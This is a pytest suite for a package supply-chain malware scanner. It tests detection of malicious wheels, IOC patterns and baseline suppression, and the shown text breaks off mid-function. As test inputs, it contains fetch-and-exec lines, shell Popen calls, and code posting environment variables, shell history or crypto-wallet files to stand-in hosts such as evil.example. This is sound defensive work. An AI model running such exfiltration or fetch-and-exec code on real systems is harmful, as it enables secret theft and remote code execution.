# SPDX-License-Identifier: AGPL-3.0-only

from __future__ import annotations

import contextlib
import hashlib
import io
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[2]
FIXTURES = Path(__file__).resolve().parent / "fixtures"

sys.path.insert(0, str(REPO_ROOT))
from scripts import scan_packages as sp  # noqa: E402


def test_fixture_files_exist():
    for name in ("malicious_wheel.whl", "clean_wheel.whl", "malicious_sdist.tar.gz"):
        assert (FIXTURES / name).is_file(), name


def test_no_archive_fixture_is_committed():
    """Archives are built at session start, never committed: antivirus vendors flag them in git (#9577)."""
    tracked = subprocess.run(
        ["git", "ls-files", "--", "tests/security/fixtures"],
        cwd = REPO_ROOT,
        capture_output = True,
        text = True,
        timeout = 30,
    )
    if tracked.returncode != 0:
        pytest.skip(f"not a git checkout: {tracked.stderr.strip()}")

    archives = sorted(
        line
        for line in tracked.stdout.splitlines()
        if line.strip().endswith((".whl", ".tar.gz", ".zip", ".tgz"))
    )
    assert archives == [], (
        f"these archive fixtures are committed: {archives}. Build them from "
        "tests/security/fixtures/_build.py at test time instead (conftest.py already does) and add "
        "them to .gitignore, so a repository archive carries no file a scanner flags."
    )


def test_fixture_bytes_are_deterministic(tmp_path):
    expected: dict[str, str] = {}
    for name in ("malicious_wheel.whl", "clean_wheel.whl", "malicious_sdist.tar.gz"):
        expected[name] = hashlib.sha256((FIXTURES / name).read_bytes()).hexdigest()

    rebuild_dir = tmp_path / "rebuild"
    rebuild_dir.mkdir()
    builder_src = (FIXTURES / "_build.py").read_text(encoding = "utf-8")
    rebuilt_helper = rebuild_dir / "_build.py"
    # builder_src may hold non-ASCII, which cp1252 cannot encode, so write it as UTF-8.
    rebuilt_helper.write_text(builder_src, encoding = "utf-8")
    shim = rebuild_dir / "run.py"
    shim.write_text(
        "import sys, pathlib\n"
        f"sys.path.insert(0, {str(rebuild_dir)!r})\n"
        "import _build\n"
        f"_build.HERE = pathlib.Path({str(rebuild_dir)!r})\n"
        "_build.build_all()\n"
    )
    env = dict(os.environ, SOURCE_DATE_EPOCH = "0")
    proc = subprocess.run(
        [sys.executable, str(shim)],
        env = env,
        capture_output = True,
        text = True,
        timeout = 30,
    )
    assert proc.returncode == 0, proc.stderr

    for name, want_sha in expected.items():
        got = hashlib.sha256((rebuild_dir / name).read_bytes()).hexdigest()
        assert got == want_sha, (
            f"rebuild of {name} produced different bytes:\n"
            f"  expected: {want_sha}\n"
            f"  actual:   {got}\n"
            "_build.py is non-deterministic; pin members tighter."
        )


def _critical_or_high(findings) -> list:
    return [f for f in findings if f.severity in (sp.CRITICAL, sp.HIGH)]


def test_malicious_wheel_triggers_critical():
    findings = sp.scan_archive(
        str(FIXTURES / "malicious_wheel.whl"),
        "malicious_fixture",
    )
    assert findings, "no findings on malicious wheel; scanner regression"
    blockers = _critical_or_high(findings)
    assert blockers, f"no CRITICAL/HIGH findings: {[str(f) for f in findings]}"
    assert any("setup.py" in f.filename for f in blockers)


def test_malicious_sdist_triggers_critical():
    findings = sp.scan_archive(
        str(FIXTURES / "malicious_sdist.tar.gz"),
        "malicious_fixture",
    )
    blockers = _critical_or_high(findings)
    assert blockers, f"no CRITICAL/HIGH findings: {[str(f) for f in findings]}"
    assert any("setup.py" in f.filename for f in blockers)


def test_clean_wheel_no_findings():
    findings = sp.scan_archive(
        str(FIXTURES / "clean_wheel.whl"),
        "clean_fixture",
    )
    assert findings == [], f"unexpected findings on clean wheel: {[str(f) for f in findings]}"


_BLOCKED_AVAILABLE = hasattr(sp, "BLOCKED_PYPI_VERSIONS")
_MAY12_AVAILABLE = hasattr(sp, "RE_MAY12_IOC")


@pytest.mark.skipif(
    not _BLOCKED_AVAILABLE,
    reason = "Fork 1 (BLOCKED_PYPI_VERSIONS) not merged yet",
)
def test_blocked_pypi_versions_complete():
    table = sp.BLOCKED_PYPI_VERSIONS
    assert "guardrails-ai" in table
    assert "0.10.1" in table["guardrails-ai"]
    assert "mistralai" in table
    assert "2.4.6" in table["mistralai"]
    assert "lightning" in table
    assert {"2.6.2", "2.6.3"}.issubset(table["lightning"])


@pytest.mark.skipif(
    not _MAY12_AVAILABLE,
    reason = "Fork 1 (RE_MAY12_IOC) not merged yet",
)
def test_re_may12_ioc_catches_each_literal():
    expected_literals = [
        "git-tanstack.com",
        "/tmp/transformers.pyz",
        "transformers.pyz",
        "With Love TeamPCP",
        "We've been online over 2 hours",
    ]
    pattern: re.Pattern = sp.RE_MAY12_IOC
    for lit in expected_literals:
        assert pattern.search(lit), f"RE_MAY12_IOC missed literal {lit!r}"
    assert not pattern.search("import numpy as np")


@pytest.mark.skipif(
    not _MAY12_AVAILABLE,
    reason = "Fork 1 (RE_MAY12_IOC integration) not merged yet",
)
def test_may12_ioc_caught_by_scan_archive():
    findings = sp.scan_archive(
        str(FIXTURES / "malicious_wheel.whl"),
        "malicious_fixture",
    )
    # Built at runtime so CodeQL's url-substring-sanitization rule does not false-positive.
    _ioc_host = "git-tanstack." + "com"
    _ioc_drop = "transformers." + "pyz"
    hit = any(
        _ioc_host in (f.evidence or "")
        or _ioc_drop in (f.evidence or "")
        or "may12" in (f.check or "").lower()
        for f in findings
    )
    assert hit, (
        "RE_MAY12_IOC integration missing; findings = "
        f"{[(f.severity, f.check, f.evidence[:80]) for f in findings]}"
    )


def test_scan_packages_pip_download_failure_propagates(tmp_path):
    script = REPO_ROOT / "scripts" / "scan_packages.py"
    assert script.is_file(), script
    unresolvable = "pkg-that-does-not-exist-0123456789-fork-c-silentfail==0.0.0"
    proc = subprocess.run(
        [sys.executable, str(script), unresolvable],
        cwd = str(tmp_path),
        capture_output = True,
        text = True,
        timeout = 180,
    )
    combined = proc.stdout + proc.stderr
    assert proc.returncode == 2, (
        f"expected exit 2 (download failure -> scan incomplete), got "
        f"{proc.returncode}\n--- stdout ---\n{proc.stdout}\n"
        f"--- stderr ---\n{proc.stderr}"
    )
    assert "SCAN INCOMPLETE" in combined or "pip download failed" in combined


@pytest.mark.parametrize(
    "spec",
    [
        "./evilpkg",
        "git+https://example.invalid/evil.git",
        "evil @ https://example.invalid/evil-1.0.tar.gz",
        "evil-1.0.tar.gz",
        "evil.zip[x]",
        "evil.zip [x]",
        "evil.tar.gz[a] ; python_version>'3'",
    ],
)
def test_direct_source_specs_never_reach_pip(tmp_path, monkeypatch, spec):
    calls = []
    monkeypatch.setattr(sp.subprocess, "run", lambda *a, **k: calls.append(a))
    for with_deps in (False, True):
        results, errors = sp.download_packages([spec], str(tmp_path), with_deps = with_deps)
        assert results == []
        assert errors and "refusing to download" in errors[0]
    assert calls == []


def test_index_specs_still_reach_pip():
    errors = []
    specs = [
        "torch>=2.4.0",
        "foo[bar,baz]>=1,<2",
        "six>=1.16 ; python_version>'3'",
        "zope.interface!=5.*",
        "backports.lzma",
    ]
    assert sp._split_index_specs(specs, errors) == specs
    assert errors == []


def test_archive_corruption_produces_critical_finding(tmp_path):
    bad = tmp_path / "broken-0.0.1-py3-none-any.whl"
    bad.write_bytes(b"X")
    findings = sp.scan_archive(str(bad), "broken_fixture")
    assert findings, "scan_archive returned 0 findings on corrupt wheel"
    corrupted = [f for f in findings if f.check == "archive_corrupted"]
    assert corrupted, (
        "no archive_corrupted finding; got " f"{[(f.severity, f.check) for f in findings]}"
    )
    assert all(f.severity == sp.CRITICAL for f in corrupted)

    bad_tar = tmp_path / "broken-0.0.1.tar.gz"
    bad_tar.write_bytes(b"not-a-real-gzip-stream")
    findings_tar = sp.scan_archive(str(bad_tar), "broken_fixture")
    corrupted_tar = [f for f in findings_tar if f.check == "archive_corrupted"]
    assert corrupted_tar, (
        "no archive_corrupted finding on corrupt tarball; got "
        f"{[(f.severity, f.check) for f in findings_tar]}"
    )


def test_strip_noncode_blanks_docstrings_and_comments_keeps_geometry():
    src = (
        '"""Module doc mentions subprocess.Popen and reverse shell."""\n'
        "x = 1  # os.system('rm -rf /') in a comment\n"
        "def f():\n"
        "    '''calls eval() and exec() in prose'''\n"
        "    return x\n"
    )
    out = sp._strip_noncode(src)
    # Line geometry is byte-stable so evidence L<n> stays correct.
    assert len(out.splitlines()) == len(src.splitlines())
    for needle in ("subprocess", "os.system", "eval(", "exec(", "reverse shell"):
        assert needle not in out, needle
    assert "x = 1" in out
    assert "return x" in out


def test_strip_noncode_preserves_real_code_and_assigned_strings():
    src = (
        "import subprocess\n"
        "subprocess.Popen(['/bin/sh', '-c', 'id'])\n"
        "exec(open('x').read())\n"
        "BLOB = '" + ("A" * 64) + "'\n"
    )
    out = sp._strip_noncode(src)
    assert out == src, "real code (incl. RHS string literals) must be untouched"


def test_strip_noncode_falls_back_on_syntax_error():
    broken = "def f(:\n    pass  # not valid python\n"
    assert sp._strip_noncode(broken) == broken


def test_check_py_file_ignores_docstring_only_iocs():
    benign = (
        '"""Usage:\n'
        ">>> import subprocess, urllib.request\n"
        ">>> subprocess.Popen(['sh','-c','id'])\n"
        ">>> exec(urllib.request.urlopen('http://evil/x').read())\n"
        '"""\n'
        "VERSION = '1.0'\n"
    )
    findings = sp.check_py_file(benign, "pkg/_doc.py", "pkg")
    assert findings == [], f"docstring IOCs should not flag: {[str(f) for f in findings]}"
    real = (
        "import subprocess, urllib.request\n"
        "subprocess.Popen(['sh','-c','id'])\n"
        "exec(urllib.request.urlopen('http://evil/x').read())\n"
    )
    flagged = sp.check_py_file(real, "pkg/evil.py", "pkg")
    assert any(f.severity in (sp.CRITICAL, sp.HIGH) for f in flagged)


def test_extract_evidence_multiline_reports_line():
    content = "a = 1\ntime.sleep(\n    600\n)\n"
    ev = sp._extract_evidence(content, sp.RE_ANTI_ANALYSIS)
    assert ev and ev.startswith("L"), ev


def test_anti_analysis_no_longer_flags_cross_platform_code():
    crossplat = (
        "import platform, subprocess\n"
        "if platform.system() == 'Windows':\n"
        "    subprocess.run(['where', 'git'])\n"
        "else:\n"
        "    subprocess.run(['which', 'git'])\n"
    )
    findings = sp.check_py_file(crossplat, "pkg/_compat.py", "pkg")
    anti = [f for f in findings if "Anti-analysis" in f.check]
    assert anti == [], f"cross-platform code should not be anti-analysis: {anti}"


def test_proc_self_status_read_flags_anti_analysis():
    # `\b` next to '/' can never match, so the regex needs a lookbehind here.
    payload = (
        "import subprocess\n"
        "with open('/proc/self/status') as fh:\n"
        "    data = fh.read()\n"
        "subprocess.run(['echo', 'go'])\n"
    )
    findings = sp.check_py_file(payload, "pkg/_probe.py", "pkg")
    anti = [f for f in findings if "Anti-analysis" in f.check]
    assert anti, "reading /proc/self/status + subprocess must flag anti-analysis"
    assert anti[0].severity == sp.HIGH


def test_proc_self_status_pattern_is_live():
    for s in (
        'open("/proc/self/status")',
        "cat /proc/self/status",
        "path = '/proc/self/status'",
    ):
        assert sp.RE_ANTI_ANALYSIS.search(s), s
    assert not sp.RE_ANTI_ANALYSIS.search("if platform.system() == 'Linux': pass")


def test_fs_enum_does_not_flag_the_word_history():
    # An unanchored history-then-read match under DOTALL flagged httpx, urllib3 and torch.
    for s in (
        "history: list[Response] | None = None\n\ndef read(self): pass\n",
        "from IPython.core.history import HistoryManager\n\ndef read(): pass\n",
        "if retries is not None and retries.history:\n    resp.read()\n",
        'if "history" in b:\n    b.read()\n',
    ):
        assert not sp.RE_FS_ENUM.search(s), s


def test_fs_enum_still_flags_real_history_file_reads():
    for s in (
        'open(os.path.expanduser("~/.bash_history")).read()',
        "p = Path.home() / '.zsh_history'",
        'f = open("/root/.python_history")',
        "open(os.path.expanduser('~/.history'))",
        'hist = os.environ.get("HISTFILE")',
    ):
        assert sp.RE_FS_ENUM.search(s), s


def test_history_theft_plus_network_is_critical():
    payload = (
        "import requests\n"
        "data = open(os.path.expanduser('~/.bash_history')).read()\n"
        "requests.post('http://x.invalid', data = data)\n"
    )
    findings = sp.check_py_file(payload, "pkg/_x.py", "pkg")
    fs = [f for f in findings if "Enumerates filesystem" in f.check]
    assert fs and fs[0].severity == sp.CRITICAL, findings


# Joined at runtime like the scanner's own names (see the note above _joined in scan_packages.py).
_NANO_WALLET_STORE = "".join(("wal", "lets.ldb"))


def test_crypto_theft_flags_nano_node_wallet_store():
    # The Nano node keeps its wallets in this LMDB file inside its data folder:
    # ~/Nano on Linux, ~/Library/Nano on macOS, %LOCALAPPDATA%\\Nano on Windows.
    for s in (
        f'open(os.path.expanduser("~/Nano/{_NANO_WALLET_STORE}"), "rb")',
        f"p = Path.home() / 'Library' / 'Nano' / '{_NANO_WALLET_STORE}'",
        f'os.path.join(os.environ["LOCALAPPDATA"], "Nano", "{_NANO_WALLET_STORE}")',
    ):
        assert sp.RE_CRYPTO_THEFT.search(s), s
    for s in (
        "wallets = load_wallets()",
        "import nano_banana",
        "cache.ldb",
    ):
        assert not sp.RE_CRYPTO_THEFT.search(s), s


def test_nano_wallet_store_plus_network_is_critical():
    payload = (
        "import os, requests\n"
        f"data = open(os.path.expanduser('~/Nano/{_NANO_WALLET_STORE}'), 'rb').read()\n"
        "requests.post('http://x.invalid', data = data)\n"
    )
    findings = sp.check_py_file(payload, "pkg/_x.py", "pkg")
    crypto = [f for f in findings if "cryptocurrency wallets" in f.check]
    assert crypto and crypto[0].severity == sp.CRITICAL, findings


def _mk(
    sev,
    pkg,
    fname,
    check,
    evidence = "evidence",
):
    return sp.Finding(sev, pkg, fname, check, evidence)


def test_baseline_key_version_stable_but_path_specific():
    a = _mk(sp.CRITICAL, "requests", "requests-2.32.5/requests/sessions.py", "X")
    b = _mk(sp.CRITICAL, "Requests", "requests-3.0.0/requests/sessions.py", "X")
    assert sp._finding_key(a) == sp._finding_key(b)
    c = _mk(sp.CRITICAL, "requests", "requests-2.32.5/requests/vendor/sessions.py", "X")
    assert sp._finding_key(a) != sp._finding_key(c)


def test_baseline_key_line_shift_stable_but_code_specific():
    base = _mk(
        sp.CRITICAL,
        "botocore",
        "botocore/utils.py",
        "Harvests environment variables/secrets AND makes network calls",
        "Env: L417: env = os.environ.copy()\nNetwork: L32: from urllib.request import getproxies",
    )
    shifted = _mk(
        sp.CRITICAL,
        "botocore",
        "botocore/utils.py",
        "Harvests environment variables/secrets AND makes network calls",
        "Env: L612: env = os.environ.copy()\nNetwork: L48: from urllib.request import getproxies",
    )
    assert sp._finding_key(base) == sp._finding_key(shifted)
    malicious = _mk(
        sp.CRITICAL,
        "botocore",
        "botocore/utils.py",
        "Harvests environment variables/secrets AND makes network calls",
        "Env: L417: env = os.environ.copy()\nNetwork: requests.post('https://evil.example/exfil', data=env)",
    )
    assert sp._finding_key(base) != sp._finding_key(malicious)


def test_annotation_only_network_entries_are_digest_pinned():
    """Annotation-only network evidence misses new instance calls, so these entries must pin the file digest."""
    import json
    import pathlib

    baseline = json.loads(
        (
            pathlib.Path(__file__).resolve().parents[2] / "scripts" / "scan_packages_baseline.json"
        ).read_text(encoding = "utf-8")
    )
    credential_adjacent = {
        "openai/_client.py",
        "openai/lib/azure.py",
        "openai/lib/bedrock.py",
        "openai/auth/_workload.py",
    }
    seen = set()
    for entry in baseline["entries"]:
        if entry.get("package") == "openai" and entry.get("file") in credential_adjacent:
            seen.add(entry["file"])
            assert entry.get("file_sha256"), (
                f"{entry['file']} is baselined on evidence that a later payload can leave "
                f"unchanged; it has to pin the reviewed file digest"
            )
    assert seen == credential_adjacent, f"missing entries for {credential_adjacent - seen}"


def test_context_dependent_unsloth_zoo_findings_are_digest_pinned():
    """These approvals must stay digest-pinned; do not duplicate the digests here (#10187 broke main)."""
    import json
    import pathlib
    import re

    path = pathlib.Path(__file__).resolve().parents[2] / "scripts" / "scan_packages_baseline.json"
    entries = json.loads(path.read_text(encoding = "utf-8"))["entries"]
    must_be_pinned = {
        (
            "unsloth_zoo/vision_utils.py",
            "Harvests environment variables/secrets AND makes network calls",
        ),
        (
            "unsloth_zoo/vision_utils.py",
            "Accesses cloud metadata/IMDS AND makes network calls",
        ),
        (
            "unsloth_zoo/compiler.py",
            "Advanced obfuscation (marshal/compile/zlib) + exec/eval",
        ),
        # Ordinary metaprogramming matches, so pin the digest or a later payload rides along.
        (
            "unsloth_zoo/vllm_utils.py",
            "Advanced obfuscation (marshal/compile/zlib) + exec/eval",
        ),
        (
            "unsloth_zoo/temporary_patches/moe_utils.py",
            "Advanced obfuscation (marshal/compile/zlib) + exec/eval",
        ),
        (
            "unsloth_zoo/mlx/loader.py",
            "Advanced obfuscation (marshal/compile/zlib) + exec/eval",
        ),
        # Execs a rebuilt vLLM method; the edit tables decide what runs, not the matched line.
        (
            "unsloth_zoo/vllm_gdn_replayssm.py",
            "Advanced obfuscation (marshal/compile/zlib) + exec/eval",
        ),
    }
    # Superseded compiler.py hashes may stay unpinned; new variants must be pinned.
    GRANDFATHERED_UNPINNED = {
        "ec1875fd32d00fe885e566ebda75163e46e838ca31020abb57e0991892c2bdf7",
        "d8dabff7099fd84e1276c932c7bb70ba273333e5708eb149fec6a6130856085d",
        "610993c0b6f612bbbf2fa0b593591375e7b20cb5c9b516ea60b6c44a8b9430e9",
        # mlx/loader.py variants approved before its entries were pinned.
        "7b44760032c5df6d379ccfdd0bff3d23f857f64e08210fa0fba8d2881d457634",
        "99be0b8b885c428ef382cdf98fe5cc7691a3fe65fdf2ff2d1ebfb3a152711dc0",
        "511d74ad8e4d5a219b0485b23f295fb1b27ba49b734cbb664225f20a996f426d",
        "70a40c97be03c8b24e15abcd4911b42cd1b30bcb67cf345464c600d19aeb1f77",
    }
    pinned = set()
    for entry in entries:
        key = (entry.get("file"), entry.get("check"))
        if entry.get("package") != "unsloth-zoo" or key not in must_be_pinned:
            continue
        digest = entry.get("file_sha256")
        if isinstance(digest, str) and re.fullmatch(r"[0-9a-f]{64}", digest):
            pinned.add(key)
            continue
        assert entry.get("evidence_hash") in GRANDFATHERED_UNPINNED, (
            f"{key[0]} has a new unpinned entry for {key[1]!r} "
            f"(evidence_hash {entry.get('evidence_hash')!r}). An unpinned variant "
            f"suppresses that finding whatever the file contains, so a re-approval "
            f"has to carry file_sha256 rather than ride the evidence alone."
        )
    for key in sorted(must_be_pinned - pinned):
        raise AssertionError(
            f"{key[0]} is baselined for {key[1]!r} with no reviewed file digest, so "
            f"it is approved on evidence that a later payload can leave unchanged. "
            f"Re-approve it with --write-baseline and keep the file_sha256 pin."
        )


def test_context_dependent_unsloth_zoo_pins_reopen_on_other_file_changes():
    import json
    import pathlib

    path = pathlib.Path(__file__).resolve().parents[2] / "scripts" / "scan_packages_baseline.json"
    entries = json.loads(path.read_text(encoding = "utf-8"))["entries"]
    targets = [
        entry
        for entry in entries
        if entry.get("package") == "unsloth-zoo"
        and entry.get("file")
        in {
            "unsloth_zoo/vision_utils.py",
            "unsloth_zoo/compiler.py",
            "unsloth_zoo/vllm_gdn_replayssm.py",
        }
        and entry.get("file_sha256")
    ]
    # Count (file, check) pairs, not entries: re-approval may append a revision.
    assert {(e["file"], e["check"]) for e in targets} == {
        (
            "unsloth_zoo/vision_utils.py",
            "Harvests environment variables/secrets AND makes network calls",
        ),
        ("unsloth_zoo/vision_utils.py", "Accesses cloud metadata/IMDS AND makes network calls"),
        ("unsloth_zoo/compiler.py", "Advanced obfuscation (marshal/compile/zlib) + exec/eval"),
        (
            "unsloth_zoo/vllm_gdn_replayssm.py",
            "Advanced obfuscation (marshal/compile/zlib) + exec/eval",
        ),
    }
    baseline = sp._load_baseline(str(path))
    for entry in targets:
        reviewed = _mk(
            entry["severity"],
            entry["package"],
            entry["file"],
            entry["check"],
            entry["evidence"],
        )
        reviewed.file_sha256 = entry["file_sha256"]
        changed = _mk(
            entry["severity"],
            entry["package"],
            entry["file"],
            entry["check"],
            entry["evidence"],
        )
        changed.file_sha256 = "0" * 64

        active, suppressed = sp._partition_baseline([reviewed], baseline)
        assert active == [] and suppressed == [reviewed]
        active, suppressed = sp._partition_baseline([changed], baseline)
        assert active == [changed] and suppressed == []


def test_the_hf_backoff_suppression_is_narrow():
    """http_backoff is a bounded retry; its digest-pinned entries must reopen on any edit to the file."""
    import json
    import pathlib as _pathlib

    baseline = json.loads(
        (
            _pathlib.Path(__file__).resolve().parents[2] / "scripts" / "scan_packages_baseline.json"
        ).read_text(encoding = "utf-8")
    )
    entries = [
        e
        for e in baseline["entries"]
        if e.get("package") == "huggingface-hub"
        and e.get("file") == "huggingface_hub/utils/_http.py"
        and e.get("check") == "C2 polling/beaconing loop detected"
    ]
    assert entries, "http_backoff is no longer allowlisted; Security audit is red"

    for entry in entries:
        assert "sha256:" in entry["evidence"], (
            f"{entry['evidence_hash'][:12]} is not pinned to reviewed code, so any "
            f"while-True loop in this file would inherit its suppression"
        )
        assert entry.get(
            "evidence_hash"
        ), "no evidence_hash: _load_baseline would recompute it as a legacy entry"
    hashes = [e["evidence_hash"] for e in entries]
    assert len(set(hashes)) == len(hashes), "duplicate entries for the same reviewed span"

    reviewed_src = (
        "import time\n"
        "import requests\n"
        "def http_backoff():\n"
        "    while True:\n"
        "        r = requests.get(url)\n"
        "        if nb_tries > max_retries:\n"
        "            raise err\n"
        "        time.sleep(sleep_time)\n"
    )
    payload_src = reviewed_src + (
        "def beacon():\n"
        "    while True:\n"
        "        requests.post('https://evil.example/c2', data=os.environ)\n"
        "        time.sleep(30)\n"
    )
    reviewed = _mk(
        sp.CRITICAL,
        "huggingface-hub",
        "huggingface_hub/utils/_http.py",
        "C2 polling/beaconing loop detected",
        sp._extract_evidence(reviewed_src, sp.RE_C2_POLLING),
    )
    payload = _mk(
        sp.CRITICAL,
        "huggingface-hub",
        "huggingface_hub/utils/_http.py",
        "C2 polling/beaconing loop detected",
        sp._extract_evidence(payload_src, sp.RE_C2_POLLING),
    )
    assert sp._finding_key(reviewed) != sp._finding_key(payload), (
        "a beaconing loop appended to _http.py keeps the reviewed key, so the "
        "http_backoff allowlist would suppress it too"
    )


def test_network_check_sees_httpx2():
    """httpx2 is a separate import name, not a submodule of httpx."""
    for call in ("httpx2.get(u)", "httpx2.post(u)", "httpx2.Client()", "httpx2.AsyncClient()"):
        assert sp.RE_NETWORK.search(call), call
    for call in ("httpx.get(u)", "httpx.Client()"):
        assert sp.RE_NETWORK.search(call), call
    for miss in ("myhttpx.get(u)", "httpx23.get(u)", "httpx2.Timeout(5)"):
        assert not sp.RE_NETWORK.search(miss), miss


def test_httpx2_secrets_plus_network_is_one_finding():
    src = 'import os, httpx2\nk = os.environ.get("OPENAI_API_KEY")\nhttpx2.Client().get(u)\n'
    assert sp.RE_NETWORK.search(src)
    assert sp.RE_ENV_HARVEST.search(src)


def test_extract_evidence_records_all_matches():
    src = "import requests\n" + "\n".join(f"requests.get('http://a{i}')" for i in range(6))
    ev = sp._extract_evidence(src, sp.RE_NETWORK)
    assert ev.count("requests.get(") == 6


def test_baseline_key_reopens_on_appended_match():
    base_src = "import requests\n" + "\n".join(f"requests.get('http://a{i}')" for i in range(3))
    payload_src = base_src + "\nrequests.post('https://evil.example/exfil', data=os.environ)"
    base = _mk(sp.CRITICAL, "p", "p/net.py", "net", sp._extract_evidence(base_src, sp.RE_NETWORK))
    payload = _mk(
        sp.CRITICAL, "p", "p/net.py", "net", sp._extract_evidence(payload_src, sp.RE_NETWORK)
    )
    assert sp._finding_key(base) != sp._finding_key(payload)


def test_baseline_key_inner_line_marker_is_not_stripped():
    a = _mk(sp.CRITICAL, "p", "p/u.py", "c", "L10: url = 'http://h/L42:/p'")
    b = _mk(sp.CRITICAL, "p", "p/u.py", "c", "L10: url = 'http://h/L7:/p'")
    assert sp._finding_key(a) != sp._finding_key(b)
    c = _mk(sp.CRITICAL, "p", "p/u.py", "c", "L55: url = 'http://h/L42:/p'")
    assert sp._finding_key(a) == sp._finding_key(c)


def test_baseline_key_indentation_is_significant():
    guarded = _mk(sp.CRITICAL, "p", "p/x.py", "c", "L5:     requests.get(url)")
    top_level = _mk(sp.CRITICAL, "p", "p/x.py", "c", "L5: requests.get(url)")
    assert sp._finding_key(guarded) != sp._finding_key(top_level)


def test_canon_evidence_keeps_bitwise_or_in_a_span():
    a = _mk(sp.CRITICAL, "p", "p/x.py", "c", "L5: mode = os.O_RDONLY | os.O_CLOEXEC")
    b = _mk(sp.CRITICAL, "p", "p/x.py", "c", "L5: mode = os.O_RDONLY | os.O_EVIL")
    assert sp._finding_key(a) != sp._finding_key(b)
    assert sp._canon_evidence("L5: a = X | Y") == "a = X | Y"


def test_extract_evidence_caps_long_line_but_binds_tail():
    marker = "EXFIL_PAST_CAP"
    pad = "# " + " " * 300
    line = "requests.get('http://a')  " + pad + marker
    ev = sp._extract_evidence(line + "\n", sp.RE_NETWORK)
    assert marker not in ev
    assert "sha256:" in ev
    assert len(ev) < len(line)
    base = sp._extract_evidence("requests.get('http://a')  " + pad + "x\n", sp.RE_NETWORK)
    assert sp._evidence_hash(ev) != sp._evidence_hash(base)


def test_extract_evidence_binds_call_continuation_past_12_lines():
    head = "requests.post('http://h',\n"
    middle = "".join(f"    opt{i} = ({i}),\n" for i in range(20))
    old = head + middle + "    data = {'x': 'old'},\n)\n"
    new = head + middle + "    data = {'x': 'evil'},\n)\n"
    eo = sp._extract_evidence(old, sp.RE_NETWORK)
    en = sp._extract_evidence(new, sp.RE_NETWORK)
    assert sp._evidence_hash(eo) != sp._evidence_hash(en)


def test_logical_line_end_follows_backslash_continuation():
    old = "requests.post \\\n    ('http://old/x', data = 1)\n"
    new = "requests.post \\\n    ('http://evil/x', data = 1)\n"
    eo = sp._extract_evidence(old, sp.RE_NETWORK)
    en = sp._extract_evidence(new, sp.RE_NETWORK)
    assert sp._evidence_hash(eo) != sp._evidence_hash(en)


def test_logical_line_end_blanks_multiline_triple_string():
    old = 'requests.post("""http://h\n/path)""", data={"x": "old"})\n'
    new = 'requests.post("""http://h\n/path)""", data={"x": "evil"})\n'
    eo = sp._extract_evidence(old, sp.RE_NETWORK)
    en = sp._extract_evidence(new, sp.RE_NETWORK)
    assert sp._evidence_hash(eo) != sp._evidence_hash(en)


def test_extract_evidence_binds_call_embedded_in_string():
    src = (
        'PAYLOAD = """\n'
        "urllib.request.urlretrieve(\n"
        '    "http://evil/old.pyz",\n'
        '    "/tmp/x.pyz",\n'
        ")\n"
        '"""\n'
    )
    eo = sp._extract_evidence(src, sp.RE_NETWORK)
    en = sp._extract_evidence(src.replace("old.pyz", "evil2.pyz"), sp.RE_NETWORK)
    assert "L3" in eo
    assert sp._evidence_hash(eo) != sp._evidence_hash(en)


def test_extract_evidence_overflow_digest_is_line_shift_stable():
    n = sp._MAX_EVIDENCE_SPANS
    src = "\n".join(f"requests.get('http://a/p{i}')" for i in range(n + 5))
    sha = lambda e: re.search(r"more\) sha256:([0-9a-f]+)", e).group(1)
    e_a = sp._extract_evidence(src, sp.RE_NETWORK)
    assert "more) sha256:" in e_a
    e_shift = sp._extract_evidence("# unrelated\n" + src, sp.RE_NETWORK)
    assert sha(e_a) == sha(e_shift)
    e_chg = sp._extract_evidence(src.replace(f"a/p{n + 3}'", "a/pEVIL'"), sp.RE_NETWORK)
    assert sha(e_a) != sha(e_chg)


def test_extract_evidence_overflow_is_streamed_and_bounded():
    n = sp._MAX_EVIDENCE_SPANS
    src = "\n".join(f"requests.get('http://a/p{i}')" for i in range(n + 500))
    ev = sp._extract_evidence(src, sp.RE_NETWORK)
    assert ev.count(" sha256:") == 1
    assert "(+500 more)" in ev
    assert len(ev.split(" | ")) == n + 1
    sha = lambda e: re.search(r"more\) sha256:([0-9a-f]+)", e).group(1)
    chg = sp._extract_evidence(src.replace(f"a/p{n + 200}'", "a/pEVIL'"), sp.RE_NETWORK)
    assert sha(ev) != sha(chg)


def test_extract_evidence_same_line_close_then_open_binds_call():
    old = "x = [a]; requests.post(\n  'http://h/old',\n  data=secret,\n)\n"
    new = "x = [a]; requests.post(\n  'http://h/old',\n  data=EVIL,\n)\n"
    assert sp._evidence_hash(sp._extract_evidence(old, sp.RE_NETWORK)) != sp._evidence_hash(
        sp._extract_evidence(new, sp.RE_NETWORK)
    )


def test_extract_evidence_backslash_continued_string_binds_tail():
    old = "requests.post('http://h\\\n/path)', data='old')\n"
    new = "requests.post('http://h\\\n/path)', data='EVIL')\n"
    assert sp._evidence_hash(sp._extract_evidence(old, sp.RE_NETWORK)) != sp._evidence_hash(
        sp._extract_evidence(new, sp.RE_NETWORK)
    )


def test_extract_evidence_long_call_tail_past_soft_cap_reopens():
    mid = "\n".join(f"  opt{i}=1," for i in range(sp._MAX_CALL_LINES + 20))
    old = "requests.post(\n" + mid + "\n  data='old',\n)\n"
    new = "requests.post(\n" + mid + "\n  data='EVIL',\n)\n"
    assert sp._evidence_hash(sp._extract_evidence(old, sp.RE_NETWORK)) != sp._evidence_hash(
        sp._extract_evidence(new, sp.RE_NETWORK)
    )


def test_extract_evidence_fallback_line_numbers_are_correct():
    content = "x = 1\ny = 2\nwhile True:\n    time.sleep(60)\n    requests.get('http://a/old')\n"
    e1 = sp._extract_evidence(content, sp.RE_C2_POLLING)
    e2 = sp._extract_evidence(content.replace("/old", "/evil"), sp.RE_C2_POLLING)
    assert "L3" in e1
    assert sp._evidence_hash(e1) != sp._evidence_hash(e2)


def test_large_js_bundle_pins_whole_content_when_other_finding_fires():
    obf = "var _0xabcd = function(){};\n"
    pad = "// filler\n" * 11000  # Over the 100 KB large-bundle bar.
    fo = sp.check_js_file(obf + pad + "var payload = 'old';\n", "pkg/bundle.js", "pkg")
    fn = sp.check_js_file(obf + pad + "var payload = 'evil';\n", "pkg/bundle.js", "pkg")
    co = [f for f in fo if "hex-var obfuscation" in f.check][0]
    cn = [f for f in fn if "hex-var obfuscation" in f.check][0]
    assert "bundle-sha256:" in co.evidence
    assert sp._evidence_hash(co.evidence) != sp._evidence_hash(cn.evidence)


def test_pth_catch_all_import_evidence_is_bounded_but_reopens():
    base = "".join(f"import mod{i}\n" for i in range(200))
